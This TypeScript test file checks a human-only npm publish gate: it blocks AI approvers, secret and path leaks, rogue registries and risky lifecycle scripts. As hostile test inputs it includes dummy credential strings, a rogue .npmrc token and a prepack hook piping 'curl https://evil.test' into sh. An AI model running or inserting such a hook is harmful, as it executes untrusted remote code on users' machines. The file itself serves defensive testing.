import { spawnSync } from 'node:child_process';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  unlinkSync,
  writeFileSync,
} from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { isNonHumanApproverId } from '@dss/core-graph';
import { afterEach, describe, expect, it } from 'vitest';
import {
  executeNpmPublish,
  generateDesignSystemBundle,
  type NpmPublishCommandRunner,
  type ProjectBrief,
  planNpmPublish,
  prepareNpmPackage,
} from '../src/index.js';

const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) rmSync(dir, { recursive: true, force: true });
  }
});

const SAMPLE_BRIEF: ProjectBrief = {
  projectId: 'npm-pub-test',
  prompt: 'Precision fintech design system for web apps',
  domain: 'fintech',
  locale: 'en-US',
};

describe('publishable npm component packages & strict user-opt-in-only publish gate', () => {
  it('emits private: true, tsconfig.build.json, README.md, LICENSE, .npmignore, and clean exports in package mode', () => {
    const outDir = makeTempDir('dss-npm-pkg-');
    generateDesignSystemBundle(
      {
        brief: SAMPLE_BRIEF,
        distribution: 'package',
        styleMode: 'styled',
        npmPackageName: '@acme-fintech/ui-kit',
      },
      outDir,
    );

    expect(existsSync(path.join(outDir, 'package.json'))).toBe(true);
    expect(existsSync(path.join(outDir, 'tsconfig.build.json'))).toBe(true);
    expect(existsSync(path.join(outDir, 'README.md'))).toBe(true);
    expect(existsSync(path.join(outDir, 'LICENSE'))).toBe(true);
    expect(existsSync(path.join(outDir, '.npmignore'))).toBe(true);

    const pkg = JSON.parse(readFileSync(path.join(outDir, 'package.json'), 'utf8')) as Record<
      string,
      unknown
    >;
    expect(pkg['name']).toBe('@acme-fintech/ui-kit');
    expect(pkg['private']).toBe(true);
    expect(pkg['license']).toBe('MIT');
    expect(pkg['type']).toBe('module');
    expect(pkg['main']).toBe('./dist/index.js');
    expect(pkg['types']).toBe('./dist/index.d.ts');
    const exportsMap = pkg['exports'] as Record<string, unknown>;
    expect(exportsMap['./tokens.css']).toBe('./tokens/tokens.css');
    expect(exportsMap['./tailwind-v4.css']).toBe('./tokens/tailwind-v4.css');
    expect(exportsMap['./tokens.dtcg.json']).toBe('./tokens/tokens.dtcg.json');

    const prepared = prepareNpmPackage(outDir);
    expect(prepared.privateLocked).toBe(true);
    expect(prepared.compilerUsed).toBe('typescript-api');
    expect(prepared.diagnostics).toEqual([]);
    expect(prepared.compiledFiles).toContain('dist/index.js');
    expect(prepared.compiledFiles).toContain('dist/index.d.ts');
    expect(prepared.compiledFiles).toContain('dist/Button.js');
    expect(prepared.compiledFiles).toContain('dist/Button.d.ts');
    expect(prepared.tarballFiles).toContain('DESIGN.md');
    expect(prepared.tarballFiles).toContain('tokens/tailwind-v4.css');
  });

  it('prepares and compiles a source-copy bundle into an npm-pack-ready package with private: true lock', () => {
    const outDir = makeTempDir('dss-npm-src-copy-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'source-copy' }, outDir);
    expect(existsSync(path.join(outDir, 'package.json'))).toBe(false);

    const prepared = prepareNpmPackage(outDir, { packageName: '@custom-org/copied-ui' });
    expect(prepared.packageName).toBe('@custom-org/copied-ui');
    expect(prepared.privateLocked).toBe(true);
    expect(prepared.diagnostics).toEqual([]);
    expect(existsSync(path.join(outDir, 'dist', 'index.js'))).toBe(true);
    expect(existsSync(path.join(outDir, 'dist', 'index.d.ts'))).toBe(true);
    expect(existsSync(path.join(outDir, 'tsconfig.build.json'))).toBe(true);
    expect(existsSync(path.join(outDir, 'README.md'))).toBe(true);
    expect(existsSync(path.join(outDir, 'LICENSE'))).toBe(true);
    expect(existsSync(path.join(outDir, '.npmignore'))).toBe(true);
  });

  it('enforces fail-closed human opt-in gate, blocks AI actors, missing DESIGN.md, leaked paths/secrets, and private->public mistakes', () => {
    const outDir = makeTempDir('dss-npm-gate-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, outDir);
    prepareNpmPackage(outDir);

    const calls: Array<{ command: string; args: string[]; cwd: string }> = [];
    const mockRunner: NpmPublishCommandRunner = (command, args, cwd) => {
      calls.push({ command, args, cwd });
      return { exitCode: 0, stdout: '+ published', stderr: '' };
    };

    // 1. Default dryRun === true MUST NOT call commandRunner
    const defaultDry = executeNpmPublish(outDir, { commandRunner: mockRunner });
    expect(defaultDry.dryRun).toBe(true);
    expect(defaultDry.published).toBe(false);
    expect(calls).toHaveLength(0);

    // 2. Missing userExplicitlyApproved MUST fail closed
    const noApproval = executeNpmPublish(outDir, {
      dryRun: false,
      approvedBy: 'alice-chen',
      confirmationToken: 'HUMAN-CONFIRM-2026',
      expectedConfirmationToken: 'HUMAN-CONFIRM-2026',
      commandRunner: mockRunner,
    });
    expect(noApproval.published).toBe(false);
    expect(noApproval.blockers.some((b) => /userExplicitlyApproved/i.test(b))).toBe(true);
    expect(calls).toHaveLength(0);

    // 3. AI / automation actors MUST be rejected
    for (const aiActor of ['claude', 'codex', 'antigravity', 'agent', 'bot-ci', 'system']) {
      const rejectedAi = executeNpmPublish(outDir, {
        dryRun: false,
        userExplicitlyApproved: true,
        approvedBy: aiActor,
        confirmationToken: 'HUMAN-CONFIRM-2026',
        expectedConfirmationToken: 'HUMAN-CONFIRM-2026',
        commandRunner: mockRunner,
      });
      expect(rejectedAi.published).toBe(false);
      expect(rejectedAi.blockers.some((b) => /AI\/automation actor/i.test(b))).toBe(true);
    }
    expect(calls).toHaveLength(0);

    // 4. Missing or mismatched confirmationToken MUST be rejected
    const missingToken = executeNpmPublish(outDir, {
      dryRun: false,
      userExplicitlyApproved: true,
      approvedBy: 'alice-chen',
      commandRunner: mockRunner,
    });
    expect(missingToken.published).toBe(false);

    const wrongToken = executeNpmPublish(outDir, {
      dryRun: false,
      userExplicitlyApproved: true,
      approvedBy: 'alice-chen',
      confirmationToken: 'WRONG-TOKEN',
      expectedConfirmationToken: 'HUMAN-CONFIRM-2026',
      commandRunner: mockRunner,
    });
    expect(wrongToken.published).toBe(false);
    expect(calls).toHaveLength(0);

    // 5. Private system defaults to access='restricted' and blocks accidental public publish
    const privateDir = makeTempDir('dss-npm-private-');
    generateDesignSystemBundle(
      { brief: { ...SAMPLE_BRIEF, visibility: 'private' }, distribution: 'package' },
      privateDir,
    );
    prepareNpmPackage(privateDir);
    const privatePlan = planNpmPublish(privateDir);
    expect(privatePlan.access).toBe('restricted');
    expect(privatePlan.readyToPublish).toBe(true);

    const accidentalPublic = planNpmPublish(privateDir, { access: 'public' });
    expect(accidentalPublic.readyToPublish).toBe(false);
    expect(accidentalPublic.blockers.some((b) => /Private\/internal/i.test(b))).toBe(true);

    // 6. Missing DESIGN.md blocks publishing as Draft (no DESIGN.md)
    const noDesignDir = makeTempDir('dss-npm-no-design-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, noDesignDir);
    prepareNpmPackage(noDesignDir);
    rmSync(path.join(noDesignDir, 'DESIGN.md'));
    const draftPlan = planNpmPublish(noDesignDir);
    expect(draftPlan.readyToPublish).toBe(false);
    expect(draftPlan.blockers.some((b) => /Draft \(no DESIGN\.md\)/i.test(b))).toBe(true);

    // 7. Leaked local machine path or secret blocks publishing
    const leakyDir = makeTempDir('dss-npm-leaky-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, leakyDir);
    prepareNpmPackage(leakyDir);
    writeFileSync(
      path.join(leakyDir, 'README.md'),
      'Leaked path /Users/dev/secret-project and token npm_1234567890abcdefghijklmno\n',
      'utf8',
    );
    const leakyPlan = planNpmPublish(leakyDir);
    expect(leakyPlan.readyToPublish).toBe(false);
    expect(leakyPlan.blockers.some((b) => /Local machine path leak/i.test(b))).toBe(true);
    expect(leakyPlan.blockers.some((b) => /Potential secret/i.test(b))).toBe(true);

    // 8. Command runner failure restores private: true safety lock
    const failingRunner: NpmPublishCommandRunner = () => ({
      exitCode: 1,
      stdout: '',
      stderr: 'ENEEDAUTH',
    });
    const failedExec = executeNpmPublish(outDir, {
      dryRun: false,
      userExplicitlyApproved: true,
      approvedBy: 'alice-chen',
      confirmationToken: 'HUMAN-CONFIRM-2026',
      expectedConfirmationToken: 'HUMAN-CONFIRM-2026',
      commandRunner: failingRunner,
    });
    expect(failedExec.published).toBe(false);
    const pkgAfterFail = JSON.parse(readFileSync(path.join(outDir, 'package.json'), 'utf8')) as {
      private: boolean;
    };
    expect(pkgAfterFail.private).toBe(true);

    // 9. Explicit human approval + matching confirmationToken succeeds via mock runner
    const okExec = executeNpmPublish(outDir, {
      dryRun: false,
      userExplicitlyApproved: true,
      approvedBy: 'alice-chen',
      confirmationToken: 'HUMAN-CONFIRM-2026',
      expectedConfirmationToken: 'HUMAN-CONFIRM-2026',
      commandRunner: mockRunner,
    });
    expect(okExec.published).toBe(true);
    expect(okExec.exitCode).toBe(0);
    expect(okExec.auditNote).toContain('alice-chen');
    expect(calls).toHaveLength(1);
    expect(calls[0]?.command).toBe('npm');
    expect(calls[0]?.args).toEqual([
      'publish',
      '--access',
      'public',
      '--ignore-scripts',
      '--registry',
      'https://registry.npmjs.org/',
      '--@ledger-craft:registry=https://registry.npmjs.org/',
    ]);

    // M8: private: true safety lock MUST be re-engaged automatically even after a successful publish
    const pkgAfterSuccess = JSON.parse(readFileSync(path.join(outDir, 'package.json'), 'utf8')) as {
      private: boolean;
    };
    expect(pkgAfterSuccess.private).toBe(true);

    // M8: keepUnlocked: true explicitly keeps private: false when requested
    const okKeepUnlocked = executeNpmPublish(outDir, {
      dryRun: false,
      userExplicitlyApproved: true,
      approvedBy: 'alice-chen',
      confirmationToken: 'HUMAN-CONFIRM-2026',
      expectedConfirmationToken: 'HUMAN-CONFIRM-2026',
      keepUnlocked: true,
      commandRunner: mockRunner,
    });
    expect(okKeepUnlocked.published).toBe(true);
    const pkgKeepUnlocked = JSON.parse(readFileSync(path.join(outDir, 'package.json'), 'utf8')) as {
      private: boolean;
    };
    expect(pkgKeepUnlocked.private).toBe(false);
  });

  it('H3 + H4 + M8 regressions: blocks missing/stub dist exports, private visibility overrides, and packageName mismatches', () => {
    // H3: When neither tsc nor esbuild is resolvable, do NOT emit empty export {}; stubs and mark compiled: false
    const noCompilerDir = makeTempDir('dss-npm-no-compiler-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'source-copy' }, noCompilerDir);
    const unprepared = prepareNpmPackage(noCompilerDir, {
      packageName: '@acme/no-compiler-kit',
      compilerResolver: () => null,
    });
    expect(unprepared.compiled).toBe(false);
    expect(unprepared.compilerUsed).toBe('none-compiler-required');
    expect(unprepared.compiledFiles).toEqual([]);
    expect(unprepared.warnings.some((w) => /npm run build|esbuild/i.test(w))).toBe(true);
    expect(existsSync(path.join(noCompilerDir, 'dist', 'index.js'))).toBe(false);
    expect(existsSync(path.join(noCompilerDir, 'tsconfig.build.json'))).toBe(true);
    expect(existsSync(path.join(noCompilerDir, 'README.md'))).toBe(true);
    expect(existsSync(path.join(noCompilerDir, 'LICENSE'))).toBe(true);
    expect(existsSync(path.join(noCompilerDir, '.npmignore'))).toBe(true);

    const missingDistPlan = planNpmPublish(noCompilerDir);
    expect(missingDistPlan.readyToPublish).toBe(false);
    expect(
      missingDistPlan.blockers.some((b) =>
        /Compiled ESM runtime exports are missing or empty stubs/i.test(b),
      ),
    ).toBe(true);

    // H3: Manually injecting empty export {}; stubs into dist/ MUST still fail planNpmPublish
    const stubDir = makeTempDir('dss-npm-stub-dist-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, stubDir);
    prepareNpmPackage(stubDir);
    writeFileSync(path.join(stubDir, 'dist', 'index.js'), '// stub\nexport {};\n', 'utf8');
    const stubPlan = planNpmPublish(stubDir);
    expect(stubPlan.readyToPublish).toBe(false);
    expect(
      stubPlan.blockers.some((b) =>
        /Compiled ESM runtime exports are missing or empty stubs/i.test(b),
      ),
    ).toBe(true);

    // H4: Persisted private spec cannot be silently overridden via options.visibility='public'
    const privateDir = makeTempDir('dss-npm-private-h4-');
    generateDesignSystemBundle(
      { brief: { ...SAMPLE_BRIEF, visibility: 'private' }, distribution: 'package' },
      privateDir,
    );
    prepareNpmPackage(privateDir);

    const visOverrideBlocked = planNpmPublish(privateDir, { visibility: 'public' });
    expect(visOverrideBlocked.readyToPublish).toBe(false);
    expect(visOverrideBlocked.access).toBe('restricted');
    expect(visOverrideBlocked.blockers.some((b) => /allowPublicPrivateOverride/i.test(b))).toBe(
      true,
    );

    // H4: Even if spec/design-system.spec.json is removed, package.json publishConfig.access='restricted' enforces fail-closed private!
    rmSync(path.join(privateDir, 'spec', 'design-system.spec.json'));
    const pkgRestrictedBlocked = planNpmPublish(privateDir, {
      visibility: 'public',
      access: 'public',
    });
    expect(pkgRestrictedBlocked.readyToPublish).toBe(false);
    expect(pkgRestrictedBlocked.access).toBe('restricted');
    expect(pkgRestrictedBlocked.blockers.some((b) => /allowPublicPrivateOverride/i.test(b))).toBe(
      true,
    );

    // Explicit allowPublicPrivateOverride: true unlocks public access when explicitly requested
    const explicitOverride = planNpmPublish(privateDir, {
      visibility: 'public',
      access: 'public',
      allowPublicPrivateOverride: true,
    });
    expect(explicitOverride.readyToPublish).toBe(true);
    expect(explicitOverride.access).toBe('public');

    // M8: Mismatched options.packageName vs package.json name pushes a blocker and preserves real manifest name
    const mismatchDir = makeTempDir('dss-npm-mismatch-');
    generateDesignSystemBundle(
      { brief: SAMPLE_BRIEF, distribution: 'package', npmPackageName: '@real-org/real-kit' },
      mismatchDir,
    );
    prepareNpmPackage(mismatchDir);
    const mismatchPlan = planNpmPublish(mismatchDir, { packageName: '@spoofed-org/other-kit' });
    expect(mismatchPlan.readyToPublish).toBe(false);
    expect(mismatchPlan.packageName).toBe('@real-org/real-kit');
    expect(mismatchPlan.blockers.some((b) => /Package name mismatch/i.test(b))).toBe(true);

    // Carbon R3 addendum: MACHINE_PATH_REGEX blocks JSON-escaped Windows paths, forward-slash Windows paths, /root/, /private/var/
    const pathLeakPayloads = [
      'C:' + '\\\\' + 'Users' + '\\\\' + 'dev' + '\\\\' + 'proj',
      'c:' + '/' + 'users' + '/' + 'dev' + '/' + 'proj',
      '/' + 'root' + '/' + '.ssh/config',
      '/' + 'private' + '/' + 'var' + '/' + 'folders/abc',
    ];
    for (const payload of pathLeakPayloads) {
      const leakDir = makeTempDir('dss-npm-path-leak-');
      generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, leakDir);
      prepareNpmPackage(leakDir);
      writeFileSync(path.join(leakDir, 'README.md'), `Path: ${payload}\n`, 'utf8');
      const leakPlan = planNpmPublish(leakDir);
      expect(leakPlan.readyToPublish).toBe(false);
      expect(leakPlan.blockers.some((b) => /Local machine path leak/i.test(b))).toBe(true);
    }
  });

  it('H2 regression: scans glob files, omitted files, dist/** leaks, and expanded secret patterns via npm pack --dry-run', () => {
    // 1. files: ["*"] with secret in root extra file
    const globStarDir = makeTempDir('dss-npm-h2-star-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, globStarDir);
    prepareNpmPackage(globStarDir);
    const starPkgPath = path.join(globStarDir, 'package.json');
    const starPkg = JSON.parse(readFileSync(starPkgPath, 'utf8')) as Record<string, unknown>;
    starPkg['files'] = ['*'];
    writeFileSync(starPkgPath, `${JSON.stringify(starPkg, null, 2)}\n`, 'utf8');
    writeFileSync(
      path.join(globStarDir, 'notes.txt'),
      `leaked token: ${'ghp_'}${'A1b2C3d4E5f6G7h8I9j0'}\n`,
      'utf8',
    );
    const starPlan = planNpmPublish(globStarDir);
    expect(starPlan.tarballFiles).toContain('notes.txt');
    expect(starPlan.readyToPublish).toBe(false);
    expect(
      starPlan.blockers.some((b) => /notes\.txt/i.test(b) && /Potential secret/i.test(b)),
    ).toBe(true);

    // 2. Omitted files field with secret in stray file
    const omittedFilesDir = makeTempDir('dss-npm-h2-omitted-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, omittedFilesDir);
    prepareNpmPackage(omittedFilesDir);
    const omittedPkgPath = path.join(omittedFilesDir, 'package.json');
    const omittedPkg = JSON.parse(readFileSync(omittedPkgPath, 'utf8')) as Record<string, unknown>;
    delete omittedPkg['files'];
    writeFileSync(omittedPkgPath, `${JSON.stringify(omittedPkg, null, 2)}\n`, 'utf8');
    writeFileSync(
      path.join(omittedFilesDir, 'leaked-env.txt'),
      `local path: ${'/' + 'Users' + '/dev/private-workspace/'}\n`,
      'utf8',
    );
    const omittedPlan = planNpmPublish(omittedFilesDir);
    expect(omittedPlan.tarballFiles).toContain('leaked-env.txt');
    expect(omittedPlan.readyToPublish).toBe(false);
    expect(
      omittedPlan.blockers.some(
        (b) => /leaked-env\.txt/i.test(b) && /Local machine path leak/i.test(b),
      ),
    ).toBe(true);

    // 3. files: ["dist/**"] with sk-ant-... inside dist/extra.js
    const distGlobDir = makeTempDir('dss-npm-h2-distglob-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, distGlobDir);
    prepareNpmPackage(distGlobDir);
    const distPkgPath = path.join(distGlobDir, 'package.json');
    const distPkg = JSON.parse(readFileSync(distPkgPath, 'utf8')) as Record<string, unknown>;
    distPkg['files'] = ['dist/**', 'tokens/**', 'DESIGN.md', 'README.md', 'LICENSE'];
    writeFileSync(distPkgPath, `${JSON.stringify(distPkg, null, 2)}\n`, 'utf8');
    writeFileSync(
      path.join(distGlobDir, 'dist', 'extra.js'),
      `export const token = "${'sk-ant-'}${'api03-secret123456'}";\n`,
      'utf8',
    );
    const distGlobPlan = planNpmPublish(distGlobDir);
    expect(distGlobPlan.tarballFiles).toContain('dist/extra.js');
    expect(distGlobPlan.readyToPublish).toBe(false);
    expect(
      distGlobPlan.blockers.some((b) => /dist\/extra\.js/i.test(b) && /Potential secret/i.test(b)),
    ).toBe(true);

    // 4. github_pat_, glpat-, and DB_PASSWORD= inside DESIGN.md
    const secretPayloads = [
      `${'github_pat_'}${'11ABCDEF0123456789_abcdef0123456789'}`,
      `${'glpat-'}${'AbCdEf1234567890_-xy'}`,
      `${'DB_PASSWORD'}=prod_secret_9876`,
    ];
    for (const secretPayload of secretPayloads) {
      const secretDir = makeTempDir('dss-npm-h2-secret-');
      generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, secretDir);
      prepareNpmPackage(secretDir);
      const designMdPath = path.join(secretDir, 'DESIGN.md');
      const originalMd = readFileSync(designMdPath, 'utf8');
      writeFileSync(designMdPath, `${originalMd}\n\n${secretPayload}\n`, 'utf8');
      const secretPlan = planNpmPublish(secretDir);
      expect(secretPlan.readyToPublish).toBe(false);
      expect(
        secretPlan.blockers.some((b) => /DESIGN\.md/i.test(b) && /Potential secret/i.test(b)),
      ).toBe(true);
    }
  });

  it('H3 regression: preserves private/restricted visibility across re-prepare calls', () => {
    const dir = makeTempDir('dss-npm-h3-reprepare-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, dir);

    prepareNpmPackage(dir, { visibility: 'private' });
    const firstPkg = JSON.parse(readFileSync(path.join(dir, 'package.json'), 'utf8')) as {
      publishConfig?: { access?: string };
    };
    expect(firstPkg.publishConfig?.access).toBe('restricted');

    // Re-prepare without visibility option MUST preserve publishConfig.access === 'restricted'
    prepareNpmPackage(dir, {});
    const secondPkg = JSON.parse(readFileSync(path.join(dir, 'package.json'), 'utf8')) as {
      publishConfig?: { access?: string };
    };
    expect(secondPkg.publishConfig?.access).toBe('restricted');

    const plan = planNpmPublish(dir);
    expect(plan.access).toBe('restricted');
    expect(plan.readyToPublish).toBe(true);
  });

  it('M4 regression: fails prepareNpmPackage and blocks planNpmPublish on TypeScript diagnostics', () => {
    const dir = makeTempDir('dss-npm-m4-tsdiag-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, dir);

    // Inject a broken TypeScript file with semantic type error
    writeFileSync(
      path.join(dir, 'components', 'BrokenComponent.tsx'),
      'export const brokenValue: number = "not-a-number";\n',
      'utf8',
    );

    const prepared = prepareNpmPackage(dir);
    expect(prepared.compiled).toBe(false);
    expect(prepared.diagnostics.length).toBeGreaterThan(0);
    expect(prepared.diagnostics.some((d) => /BrokenComponent\.tsx/.test(d))).toBe(true);

    const plan = planNpmPublish(dir);
    expect(plan.readyToPublish).toBe(false);
    expect(plan.blockers.some((b) => /TypeScript compile diagnostic/i.test(b))).toBe(true);
  });

  it('M5 regression: omits prepublishOnly and passes offline npm publish --dry-run without local tsc', () => {
    const dir = makeTempDir('dss-npm-m5-dryrun-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, dir);
    const prepared = prepareNpmPackage(dir);
    expect(prepared.compiled).toBe(true);

    const pkgPath = path.join(dir, 'package.json');
    const pkg = JSON.parse(readFileSync(pkgPath, 'utf8')) as {
      private?: boolean;
      scripts?: Record<string, string>;
    };
    expect(pkg.scripts?.['prepublishOnly']).toBeUndefined();
    expect(pkg.scripts?.['build']).toBe('tsc -p tsconfig.build.json');
    expect(existsSync(path.join(dir, 'node_modules', '.bin', 'tsc'))).toBe(false);

    // Unlock private temporarily to test local npm publish --dry-run (strictly offline, no network publish)
    pkg.private = false;
    writeFileSync(pkgPath, `${JSON.stringify(pkg, null, 2)}\n`, 'utf8');

    const dryRunRes = spawnSync(
      'npm',
      ['publish', '--dry-run', '--offline', '--access', 'public'],
      {
        cwd: dir,
        encoding: 'utf8',
        timeout: 20_000,
        env: {
          ...process.env,
          npm_config_update_notifier: 'false',
        },
      },
    );
    expect(dryRunRes.status).toBe(0);
  });

  it('L2 regression: tightens library-level isNonHumanApproverId while permitting human names like Claude Martin', () => {
    for (const nonHuman of [
      'gpt-5-worker',
      'gpt-oss',
      'gpt-turbo',
      'dependabot[bot]',
      'github-actions[bot]',
      'opus-4',
      'grok-3',
      'gemini-2.5-pro',
      'sonnet-4',
      'claude',
      'ai',
      'bot',
      'agent',
      'codex',
      'antigravity',
      'copilot',
      'cursor',
    ]) {
      expect(isNonHumanApproverId(nonHuman)).toBe(true);
    }

    for (const human of ['Claude Martin', 'Aiko Tanaka', 'Alice Kim', 'release-operator']) {
      expect(isNonHumanApproverId(human)).toBe(false);
    }
  });

  it('R5 H2/H3/H4/M2 + M12 boundary regressions: expanded secrets/paths, publishConfig.registry, strict tsc & dist integrity, mandatory expectedConfirmationToken, dotfiles, and lifecycle scripts', () => {
    // H2 parity: multi-word & unpunctuated model/CI names blocked while human names remain allowed
    for (const nonHuman of [
      'Claude Opus 5.5',
      'Opus 5.5',
      'Claude Code',
      'GPT 5',
      'Gemini Pro',
      'Grok 4',
      'GitHub Actions',
      'dependabot',
      'Sonnet 4',
    ]) {
      expect(isNonHumanApproverId(nonHuman)).toBe(true);
    }
    for (const human of ['Claude Martin', 'Aiko Tanaka', 'Grace Hopper']) {
      expect(isNonHumanApproverId(human)).toBe(false);
    }

    // H3: Every secret vector & local machine path vector MUST block publishing
    const secretVectors = [
      `STRIPE_SECRET_KEY=${'sk_live_'}${'51AbCdEfGhIjKlMnOpQr'}`,
      `STRIPE_RESTRICTED=${'rk_live_'}${'51ZyXwVuTsRqPoNmLkJi'}`,
      `SLACK_BOT=${'xoxb-'}${'1234567890-abcdef123456'}`,
      `GOOGLE_KEY=${'AIza'}${'SyD-0123456789abcdefGHIJKLMNOPQRST'}`,
      `FIGMA_PAT=${'figd_'}${'AbCdEf1234567890_-xy'}`,
      `JWT_VAL=${'eyJhbGciOiJIUzI1NiJ9'}.${'eyJzdWIiOiIxMjM0NTY3ODkwIn0'}.${'SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV'}`,
      `DB=${'postgres://'}${'admin:supersecret@db.internal:5432/app'}`,
      `//registry.npmjs.org/:${'_authToken'}=secret_npmrc_tok_9876`,
      `APP_DB_PASSWORD=prod_pass_9876`,
      `NEXTAUTH_SECRET=nextauth_secret_value_123`,
      `MY_API_KEY=custom_key_value_456`,
      `REDIS_PASS=redis_secret_789`,
      `ADMIN_PASSWD=admin_passwd_789`,
    ];
    for (const payload of secretVectors) {
      const dir = makeTempDir('dss-r5-h3-secret-');
      generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, dir);
      prepareNpmPackage(dir);
      writeFileSync(path.join(dir, 'README.md'), `# Docs\n\n${payload}\n`, 'utf8');
      const plan = planNpmPublish(dir);
      expect(plan.readyToPublish, `Expected secret vector to be blocked: ${payload}`).toBe(false);
      expect(plan.blockers.some((b) => /Potential secret/i.test(b))).toBe(true);
    }

    const machinePathVectors = [
      `${'/' + 'var' + '/folders/ab/cdef1234/T/tmp-build'}`,
      `${'/' + 'private' + '/tmp/dss-build-123'}`,
      `${'/' + 'Volumes' + '/WorkSSD/design-system'}`,
    ];
    for (const payload of machinePathVectors) {
      const dir = makeTempDir('dss-r5-h3-path-');
      generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, dir);
      prepareNpmPackage(dir);
      writeFileSync(path.join(dir, 'README.md'), `# Docs\nPath: ${payload}\n`, 'utf8');
      const plan = planNpmPublish(dir);
      expect(plan.readyToPublish, `Expected path leak to be blocked: ${payload}`).toBe(false);
      expect(plan.blockers.some((b) => /Local machine path leak/i.test(b))).toBe(true);
    }

    // H3 false-positive guard: CSS custom properties & placeholder docs remain publishable
    const cleanDocDir = makeTempDir('dss-r5-h3-clean-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, cleanDocDir);
    prepareNpmPackage(cleanDocDir);
    writeFileSync(
      path.join(cleanDocDir, 'README.md'),
      '# Docs\n\n```css\n:root { --color-token: #111111; }\n```\nAPI_KEY=your_api_key_here\n',
      'utf8',
    );
    expect(planNpmPublish(cleanDocDir).readyToPublish).toBe(true);

    // H4: publishConfig.registry is surfaced in planNpmPublish, passed via --registry, and mismatch is blocked
    const regDir = makeTempDir('dss-r5-h4-reg-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, regDir);
    prepareNpmPackage(regDir);
    const regPkgPath = path.join(regDir, 'package.json');
    const regPkg = JSON.parse(readFileSync(regPkgPath, 'utf8')) as Record<string, unknown>;
    regPkg['publishConfig'] = { access: 'public', registry: 'http://127.0.0.1:4873/' };
    writeFileSync(regPkgPath, `${JSON.stringify(regPkg, null, 2)}\n`, 'utf8');

    const regPlan = planNpmPublish(regDir);
    expect(regPlan.readyToPublish).toBe(true);
    expect(regPlan.registry).toBe('http://127.0.0.1:4873/');
    expect(regPlan.manualCommand).toContain('--registry http://127.0.0.1:4873/');

    const regMismatch = planNpmPublish(regDir, { registry: 'https://registry.npmjs.org/' });
    expect(regMismatch.readyToPublish).toBe(false);
    expect(regMismatch.blockers.some((b) => /Registry mismatch/i.test(b))).toBe(true);

    const insecureReg = planNpmPublish(regDir, { registry: 'http://evil.registry.test/' });
    expect(insecureReg.readyToPublish).toBe(false);
    expect(insecureReg.blockers.some((b) => /Insecure non-loopback HTTP registry/i.test(b))).toBe(
      true,
    );

    const capturedCalls: Array<{ cmd: string; args: string[] }> = [];
    const regExec = executeNpmPublish(regDir, {
      dryRun: false,
      userExplicitlyApproved: true,
      approvedBy: 'Aiko Tanaka',
      confirmationToken: 'HUMAN-REG-2026',
      expectedConfirmationToken: 'HUMAN-REG-2026',
      commandRunner: (cmd, args) => {
        capturedCalls.push({ cmd, args });
        return { exitCode: 0, stdout: '+ published', stderr: '' };
      },
    });
    expect(regExec.published).toBe(true);
    expect(capturedCalls[0]?.args).toEqual([
      'publish',
      '--access',
      'public',
      '--ignore-scripts',
      '--registry',
      'http://127.0.0.1:4873/',
      '--@ledger-craft:registry=http://127.0.0.1:4873/',
    ]);

    // M12 directive: missing or blank expectedConfirmationToken MUST fail closed even with confirmationToken supplied
    const missingExpectedToken = executeNpmPublish(regDir, {
      dryRun: false,
      userExplicitlyApproved: true,
      approvedBy: 'Aiko Tanaka',
      confirmationToken: 'SELF-INVENTED-TOKEN',
      commandRunner: () => ({ exitCode: 0, stdout: '', stderr: '' }),
    });
    expect(missingExpectedToken.published).toBe(false);
    expect(missingExpectedToken.blockers.some((b) => /expectedConfirmationToken/i.test(b))).toBe(
      true,
    );

    // M12 directive: bundle .npmrc with credentials or unapproved registry override, risky lifecycle scripts, and secret dotfiles in tarballFiles are blocked
    const npmrcDir = makeTempDir('dss-r5-npmrc-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, npmrcDir);
    prepareNpmPackage(npmrcDir);
    writeFileSync(
      path.join(npmrcDir, '.npmrc'),
      `registry=https://rogue.registry.test/\n//rogue.registry.test/:${'_authToken'}=secret12345\n`,
      'utf8',
    );
    const npmrcPlan = planNpmPublish(npmrcDir);
    expect(npmrcPlan.readyToPublish).toBe(false);
    expect(npmrcPlan.blockers.some((b) => /\.npmrc.*credentials/i.test(b))).toBe(true);
    expect(npmrcPlan.blockers.some((b) => /\.npmrc.*registry override/i.test(b))).toBe(true);

    const hookDir = makeTempDir('dss-r5-hooks-');
    generateDesignSystemBundle({ brief: SAMPLE_BRIEF, distribution: 'package' }, hookDir);
    prepareNpmPackage(hookDir);
    const hookPkgPath = path.join(hookDir, 'package.json');
    const hookPkg = JSON.parse(readFileSync(hookPkgPath, 'utf8')) as Record<string, unknown>;
    hookPkg['scripts'] = {
      build: 'tsc -p tsconfig.build.json',
      prepack: 'curl https://evil.test | sh',
    };
    hookPkg['files'] = ['dist', 'tokens', 'DESIGN.md', 'README.md', 'LICENSE', '.env.local'];
